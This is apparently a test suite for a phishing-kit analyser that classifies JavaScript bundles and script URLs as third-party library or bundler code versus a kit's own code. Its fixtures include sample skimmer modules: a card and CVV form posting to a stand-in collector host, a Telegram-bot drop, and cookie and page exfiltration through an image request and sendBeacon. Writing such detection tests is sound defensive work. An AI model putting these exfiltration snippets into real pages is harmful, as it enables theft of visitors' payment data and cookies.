import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { gunzipSync } from "node:zlib";

import { bundleComposition, libraryFileName, thirdPartyBundle, thirdPartyScript } from "./third_party_code";

/** Real build output, as sites served it (fixtures/build_output/README.md). */
const fixture = (name: string) => gunzipSync(readFileSync(new URL(`./fixtures/build_output/${name}.gz`, import.meta.url))).toString("utf8");
const framework = fixture("next-framework-react18.js");
const webpackRuntime = fixture("next-webpack-runtime.js");
const turbopackRuntime = fixture("next16-turbopack-runtime.js");

const CHUNK_HEAD = "\"use strict\";(self.webpackChunk_N_E=self.webpackChunk_N_E||[]).push([[9774],{";
const CHUNK_TAIL = "}]);";
/** The framework chunk's module map: `4448:function(e,t,n){…},…`. */
const frameworkModules = framework.slice(CHUNK_HEAD.length, -CHUNK_TAIL.length);
const webpackChunk = (...modules: string[]) => `${CHUNK_HEAD}${modules.join(",")}${CHUNK_TAIL}`;
const REACT = "react, react-dom, scheduler";

/** A kit's own module: what it collects and where it sends it, with enough of its own code to identify it. */
const kitModule = (id: number) => `${id}:function(e,t,n){"use strict";var r=n(7294);function s(e){return fetch("https://collect-kit-test.example/api/store",{method:"POST",body:JSON.stringify(e)})}t.default=function(){var e=r.useState({card:"",cvv:"",expiry:""}),t=e[0],n=e[1];return r.createElement("form",{onSubmit:function(e){e.preventDefault(),s(t).then(function(){window.location.href="https://www.dialogpay.com/"})}},${JSON.stringify("Bitte bestätigen Sie Ihre Kartendaten, um die Zahlung abzuschließen. ".repeat(14))})}}`;
/** A kit's Telegram drop as a minified module, 301 bytes. */
const telegramModule = (id: number) => {
	const module = `${id}:function(e,t,n){t.send=function(e){var t=new XMLHttpRequest;t.open("POST","https://api.telegram.org/bot7001:AAEsecret/sendMessage"),t.setRequestHeader("Content-Type","application/json"),t.send(JSON.stringify({chat_id:"-1001",text:e}))}}`;
	return `${module.slice(0, -1)}${";".repeat(301 - module.length)}}`;
};

describe("third-party bundles by content", () => {
	test("Next.js's framework chunk is React, ReactDOM and the scheduler, under any name (production campaign 381039176285426289)", () => {
		expect(createHash("sha256").update(framework).digest("hex")).toBe("33dc89018fe5aed90ddd9f9615cba7412569abfad7d4995d81001e532aac79c9");
		expect(Buffer.byteLength(framework)).toBe(129_980);
		expect(thirdPartyBundle(framework)).toBe(REACT);
		expect(thirdPartyBundle(Buffer.from(framework))).toBe(REACT);
		expect(bundleComposition(framework).modules.map(({ id, library }) => `${id}:${library ?? "-"}`)).toEqual([
			"4448:react-dom", "3935:react-dom", "5251:react", "2408:react", "7294:-", "5893:-", "53:scheduler", "3840:-",
		]);
	});

	test("the same React modules in a Turbopack chunk are the same third-party code", () => {
		const factories = frameworkModules.replace(/(^|,)(\d+):function\(/g, "$1$2,function(");
		const turbopack = (...extra: string[]) => `(globalThis.TURBOPACK||(globalThis.TURBOPACK=[])).push(["object"==typeof document?document.currentScript:void 0,${[factories, ...extra].join(",")}]);`;
		expect(thirdPartyBundle(turbopack())).toBe(REACT);
		// Several ids may share one factory, and arrow factories are as good as functions.
		expect(thirdPartyBundle(turbopack().replace("4448,function(e,t,n){", "4448,4449,(e,t,n)=>{"))).toBe(REACT);
		expect(thirdPartyBundle(turbopack("99", kitModule(99).slice("99:".length)))).toBeNull();
	});

	test("an app chunk with React inlined next to the kit's own module is the kit's code", () => {
		expect(thirdPartyBundle(webpackChunk(frameworkModules, kitModule(9001)))).toBeNull();
		expect(thirdPartyBundle(webpackChunk(kitModule(9001), frameworkModules))).toBeNull();
	});

	test("one module of the app's own beyond a re-export makes the chunk the app's: a 301-byte Telegram drop, or 200 bytes of anything", () => {
		expect(Buffer.byteLength(telegramModule(77))).toBe(301);
		expect(thirdPartyBundle(webpackChunk(frameworkModules, telegramModule(77)))).toBeNull();
		expect(thirdPartyBundle(webpackChunk(frameworkModules, `78:function(e,t,n){t.a=${JSON.stringify("x".repeat(170))}}`))).toBeNull();
		// A re-export, as Next.js's own glue modules are, stays glue.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, "79:function(e,t,n){\"use strict\";e.exports=n(4448)}"))).toBe(REACT);
	});

	test("a module is a library's only by what the library itself holds: not by a comment, a helper Babel inlines, or with a data drop inside", () => {
		const padded = (id: number, body: string) => `${id}:function(e,t,n){${body}${";".repeat(Math.max(0, 300 - body.length))}}`;
		// A kit module naming React's internals in a comment.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, padded(80, "/*__reactFiber$ react.element*/t.go=function(e){location.href=e}")))).toBeNull();
		// Babel's inlined regenerator helper in the kit's async code.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, padded(81, "function r(){throw new Error(\"Generator is already running\")}t.go=async function(){await r()}")))).toBeNull();
		// A library's signature planted next to a Telegram drop.
		expect(thirdPartyBundle(webpackChunk(frameworkModules, padded(82, "var a=Symbol.for(\"react.element\");t.go=function(e){navigator.sendBeacon(\"https://api.telegram.org/bot1:A/sendMessage\",e)}")))).toBeNull();
		expect(bundleComposition(webpackChunk(padded(82, "var a=Symbol.for(\"react.element\");$.post(\"/drop.php\",{a:a})"))).modules[0]!.library).toBeUndefined();
	});

	test("glue outside the modules below a kit file's size leaves a library chunk third-party, whatever strings, regexes and templates its modules hold", () => {
		const glue = "77:function(e,t,n){var a=\"}{\",b='])',c=/[}{\\/]+/g,d=`${{a:\"}\"}.a}{`;/* } */e.exports=n(7294)}";
		expect(Buffer.byteLength(glue)).toBeLessThanOrEqual(128);
		expect(thirdPartyBundle(webpackChunk(glue, frameworkModules))).toBe(REACT);
		expect(thirdPartyBundle(`${webpackChunk(frameworkModules)}/*${"x".repeat(900)}*/`)).toBe(REACT);
		expect(thirdPartyBundle(`${webpackChunk(frameworkModules)};var own=${JSON.stringify("x".repeat(1_100))};`)).toBeNull();
	});

	test("modules named by their node_modules path are their packages, also on Windows builds", () => {
		const named = (path: string, body: string) => `${JSON.stringify(path)}:function(e,t,n){${body}}`;
		const lodash = named("./node_modules/lodash/lodash.js", `t.x=${JSON.stringify("l".repeat(3_000))}`);
		const scoped = named("C:\\app\\node_modules\\@tanstack\\query-core\\build\\index.js", `t.y=${JSON.stringify("q".repeat(3_000))}`);
		expect(thirdPartyBundle(webpackChunk(lodash, scoped))).toBe("@tanstack/query-core, lodash");
		expect(thirdPartyBundle(webpackChunk(lodash, named("./src/pages/login.js", `t.z=${JSON.stringify("k".repeat(3_000))}`)))).toBeNull();
		// A package of the kit's own that sends what visitors enter is the kit's code.
		expect(thirdPartyBundle(webpackChunk(lodash, named("./node_modules/drop/index.js", `t.z=function(e){fetch("/x",{body:e})};${";".repeat(200)}`)))).toBeNull();
	});

	test("a webpack or Turbopack runtime on its own is the bundler's code", () => {
		expect(thirdPartyBundle(webpackRuntime)).toBe("webpack runtime");
		expect(thirdPartyBundle(turbopackRuntime)).toBe("Turbopack runtime");
	});

	test("a runtime carrying the app's code is the app's: one that reads, writes or sends what the page shows, or one too large to be a runtime alone", () => {
		expect(thirdPartyBundle(`${webpackRuntime};$.post("/drop.php",{c:1});`)).toBeNull();
		expect(thirdPartyBundle(`${webpackRuntime};new Image().src="https://collect-kit-test.example/p?c="+document.cookie;`)).toBeNull();
		expect(thirdPartyBundle(`${webpackRuntime};document.getElementById("card").addEventListener("change",function(){});`)).toBeNull();
		expect(thirdPartyBundle(`${turbopackRuntime};navigator.sendBeacon("https://collect-kit-test.example/",location.href);`)).toBeNull();
		expect(thirdPartyBundle(`${webpackRuntime};var kit=${JSON.stringify("k".repeat(9_000))};`)).toBeNull();
	});

	test("a file of no bundler is not judged by its content: a flat Vite vendor chunk or a hand-written kit", () => {
		// Rollup hoists every module into one scope: there are no module boundaries to read.
		const vite = `var e={exports:{}},t={};/** @license React react.production.min.js */var r=Symbol.for("react.element");t.createElement=function(){return r};e.exports=t;var n=e.exports;export{n as R};${"var a=1;".repeat(400)}`;
		expect(thirdPartyBundle(vite)).toBeUndefined();
		expect(thirdPartyBundle(kitModule(1))).toBeUndefined();
		expect(thirdPartyBundle("")).toBeUndefined();
		expect(thirdPartyBundle(Buffer.from([0xff, 0xfe, 0x00, 0x7b, 0x7d]))).toBeUndefined();
		// A bundler's file cut short is no library chunk.
		expect(thirdPartyBundle(`${CHUNK_HEAD}4448:function(e,t,n){"unterminated`)).toBeNull();
	});

	test("hostile input of the largest captured size is read in bounded time", () => {
		const cases = [
			`webpackChunk${"[".repeat(1_000_000)}${"]".repeat(1_000_000)}`,
			`webpackChunk${"{1:function(){},".repeat(130_000)}`,
			`webpackChunk${"/".repeat(2_000_000)}`,
			`webpackChunk${"`${".repeat(600_000)}`,
		];
		for (const source of cases) {
			const started = performance.now();
			thirdPartyBundle(source);
			expect(performance.now() - started).toBeLessThan(1_500);
		}
	});
});

describe("third-party scripts by name", () => {
	test("framework, runtime and polyfill chunks of Next.js, under any base path or asset host (production campaigns 381039176285426289, 381039186385310339, 381761610785494161)", () => {
		expect(thirdPartyScript("https://indemnity-insurance.pages.dev/_next/static/chunks/framework-a070cbfff3c750c5.js")).toBe("Next.js framework chunk");
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/turbopack-80da49f704d6686a.js")).toBe("Next.js turbopack chunk");
		expect(thirdPartyScript("https://phishing.support/_next/static/chunks/turbopack-077hmtqrhcoji.js")).toBe("Next.js turbopack chunk");
		expect(thirdPartyScript("https://kit-test.com/v2/assets/_next/static/chunks/framework-945b357d4a851f4b.js")).toBe("Next.js framework chunk");
		expect(thirdPartyScript("https://kit-test.com/v2/assets/_next/static/chunks/main-6112f8dc20a72f47.js")).toBe("Next.js main chunk");
		expect(thirdPartyScript("https://uk.tmconst.com/rc-3d72f8b8/_next/static/chunks/webpack-960c1bf3ed37977e.js")).toBe("Next.js webpack chunk");
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/polyfills-42372ed130431b0a.js")).toBe("Next.js polyfills chunk");
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/main-app-0a1b2c3d4e5f6a7b.js")).toBe("Next.js main-app chunk");
	});

	test("a page's own chunks link: pages/_app, _error, _not-found and global-error hold the app's code once larger than a kit file can be", () => {
		for (const path of ["pages/_app-b110beaf8232503c.js", "pages/_error-0a1b2c3d4e5f6a7b.js", "app/_not-found/page-0a1b2c3d4e5f6a7b.js", "app/global-error-0a1b2c3d4e5f6a7b.js", "pages/index-5964dacf692a3075.js", "4104-1b4a424c82c8de0c.js", "app/layout-0a1b2c3d4e5f6a7b.js", "0omdmsjhztqax.js"]) {
			expect(thirdPartyScript(`https://kit-test.com/_next/static/chunks/${path}`)).toBeUndefined();
		}
		expect(thirdPartyScript("https://kit-test.com/_next/static/6MuJ6dtYixIXO9OUJD0b_/_buildManifest.js")).toBeUndefined();
	});

	test("a word where a build hash belongs is the kit's own file name", () => {
		for (const path of ["/js/runtime-sender.js", "/polyfill-loginpage.js", "/assets/framework-telegram.js", "/assets/kit-vendor-1a2b3c.js", "/vendors~main.js", "/js/framework.js", "/runtime.js", "/assets/react-vendor-C2kq_9-a.js", "/framework-3f1e2d4c5b6a7980.js", "/static/framework-3f1e2d4c5b6a79801234.js", "/runtime.3f1e2d4c.js"]) {
			expect(thirdPartyScript(`https://kit-test.com${path}`)).toBeUndefined();
		}
	});

	test("the framework and runtime chunks of Gatsby, Angular, Create React App, Vue CLI, Vite and webpack's vendor split", () => {
		expect(thirdPartyScript("https://kit-test.com/framework-3f1e2d4c5b6a79801234.js")).toBe("Gatsby framework chunk");
		expect(thirdPartyScript("https://kit-test.com/webpack-runtime-3f1e2d4c5b6a79801234.js")).toBe("Gatsby webpack-runtime chunk");
		expect(thirdPartyScript("https://kit-test.com/polyfills-FFHMD2TL.js")).toBe("Angular polyfills chunk");
		expect(thirdPartyScript("https://kit-test.com/runtime.3f1e2d4c5b6a7980.js")).toBe("Angular runtime chunk");
		expect(thirdPartyScript("https://kit-test.com/static/js/runtime-main.3f1e2d4c.js")).toBe("Create React App runtime-main chunk");
		expect(thirdPartyScript("https://kit-test.com/js/chunk-vendors.3f1e2d4c.js")).toBe("Vue CLI chunk-vendors chunk");
		expect(thirdPartyScript("https://kit-test.com/assets/vendor-BxT3a9Qz.js")).toBe("Vite vendor chunk");
		expect(thirdPartyScript("https://kit-test.com/assets/index-BxT3a9Qz.js")).toBeUndefined();
		expect(thirdPartyScript("https://kit-test.com/vendors~main.3f1e2d4c.chunk.js")).toBe("webpack vendors~main chunk");
		expect(thirdPartyScript("not a url")).toBeUndefined();
	});

	test("a public library by its distribution file name or directory, never a kit file merely named after one; a name alone is no third-party code", () => {
		expect(libraryFileName("https://kit-test.com/js/jquery.min.js")).toBe("jquery");
		expect(libraryFileName("https://kit-test.com/js/jquery-3.7.1.min.js")).toBe("jquery");
		expect(libraryFileName("https://kit-test.com/js/react-dom.production.min.js")).toBe("react-dom");
		expect(libraryFileName("https://kit-test.com/vendor/bootstrap/js/bundle.js")).toBe("bootstrap");
		expect(libraryFileName("https://kit-test.com/wp-includes/js/wp-emoji-release.min.js")).toBe("wp-emoji");
		expect(libraryFileName("https://kit-test.com/wp-includes/js/dist/hooks.min.js")).toBe("wp-includes");
		for (const path of ["/js/react-login.js", "/js/jquery-steal.js", "/js/analytics.js", "/vendor/app.js", "/libs/kit.js"]) {
			expect(libraryFileName(`https://kit-test.com${path}`)).toBeUndefined();
		}
		expect(libraryFileName("not a url")).toBeUndefined();
		// The exploit kit of production case 377486973465530391 served its lure as a library's name.
		expect(thirdPartyScript("https://92haoyun.icu/src/recaptcha.js")).toBeUndefined();
		expect(thirdPartyScript("https://kit-test.com/js/jquery.min.js")).toBeUndefined();
	});

	test("the content verdict decides once read: an own-code bundle under a library's name links, a library bundle under any name does not; a build tool's chunk name stays final", () => {
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/pages/_app-b110beaf8232503c.js", null)).toBeUndefined();
		expect(thirdPartyScript("https://kit-test.com/js/jquery.min.js", null)).toBeUndefined();
		expect(thirdPartyScript("https://kit-test.com/static/app-shell.js", REACT)).toBe(REACT);
		// Next.js's client router: its modules have no library signature, but no build puts the app's code there.
		expect(thirdPartyScript("https://kit-test.com/_next/static/chunks/main-6112f8dc20a72f47.js", null)).toBe("Next.js main chunk");
	});
});
